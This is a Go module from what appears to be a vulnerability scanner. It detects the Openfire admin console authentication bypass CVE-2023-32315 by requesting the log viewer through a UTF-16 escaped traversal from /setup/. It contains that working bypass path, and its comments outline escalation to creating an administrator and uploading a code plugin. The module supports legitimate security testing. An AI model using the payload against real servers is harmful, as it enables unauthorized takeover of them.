package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"regexp"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Openfire{}) }

const ruleOpenfireSetup = "app.openfire.cve-2023-32315"

// openfireBypass reaches the console's log viewer from /setup/, which
// needs no session, through %u002e%u002e, which Openfire's path traversal
// filter doesn't decode. A variable for the tests: Go's server refuses
// %u escapes.
var openfireBypass = "/setup/setup-s/%u002e%u002e/%u002e%u002e/log.jsp" //nolint:gosec // a path, not a credential

var openfireVersion = regexp.MustCompile(`Openfire, Version: ([0-9.]+)`)

// Openfire checks Openfire's admin console for CVE-2023-32315 (3.10.0 to
// 4.6.7, 4.7.0 to 4.7.4): /setup/ pages need no session, and a UTF-16
// escaped ../ (%u002e%u002e) from there reaches any console page, without
// credentials: creating an administrator, then uploading a plugin (code).
// Exploited widely (CISA KEV).
//
// On Openfire's console (its login page, which names the version; where
// that doesn't rule it out), it asks for the console's log viewer through
// the setup path, after confirming that /log.jsp itself sends it to sign
// in: the viewer served is the finding. Only its title is kept, not the
// log. GET requests only. Validated on 4.7.4 and 4.7.5 in
// test/labs/openfire.
type Openfire struct{}

func (Openfire) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.openfire",
		Name: "Openfire admin console authentication bypass (CVE-2023-32315)",
		Description: "On Openfire's admin console, asks for its log viewer as /setup/setup-s/%u002e%u002e/%u002e%u002e/log.jsp, " +
			"after /log.jsp is sent to sign in: served that way, any console page can be reached without credentials. " +
			"GET requests only; the log isn't kept.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "openfire", "java", "auth"},
		Rules:         []string{ruleOpenfireSetup},
	}
}

func openfireAffected(v string) bool {
	pv, ok := versions.ParseVersion(v)
	if !ok {
		return true
	}
	in := func(lo, hi string) bool {
		l, _ := versions.ParseVersion(lo)
		h, _ := versions.ParseVersion(hi)
		return versions.Compare(pv, l) >= 0 && versions.Compare(pv, h) <= 0
	}
	return in("3.10.0", "4.6.7") || in("4.7.0", "4.7.4")
}

func (Openfire) Run(ctx context.Context, env *engine.Env) error {
	login, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/login.jsp"}).String())
	if err != nil || !bytes.Contains(login.Body, []byte("Openfire Admin Console")) {
		return nil
	}
	version := ""
	if m := openfireVersion.FindSubmatch(login.Body); m != nil {
		version = string(m[1])
		if !openfireAffected(version) {
			env.Note("Openfire " + version + " is outside CVE-2023-32315's range: not tried")
			return nil
		}
	}
	direct, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/log.jsp"}).String())
	if err != nil || direct.Response.StatusCode == http.StatusOK {
		return nil // open anyway: not a bypass
	}
	req, err := rawRequest(ctx, env, http.MethodGet, openfireBypass, "")
	if err != nil {
		return nil
	}
	ex, err := env.HTTP.Do(req)
	if err != nil || ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte("<title>openfire.log")) {
		return nil
	}
	ev := ex.Evidence()
	if ev.Response != nil {
		ev.Response.Body = "" // the server's log: kept out of the report
	}
	ev.Payload = openfireBypass
	ev.Highlight = "openfire.log"
	ev.Data = map[string]string{"version": version,
		"shown": "the console's log viewer was served through the setup path; /log.jsp itself sent the request to sign in"}
	env.Emit(finding.Finding{RuleID: ruleOpenfireSetup, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: env.Target.Scheme + "://" + env.Target.Host + "/setup/", Method: http.MethodGet,
			Parameter: "path", ParameterIn: "path"},
		Evidence: ev})
	return nil
}
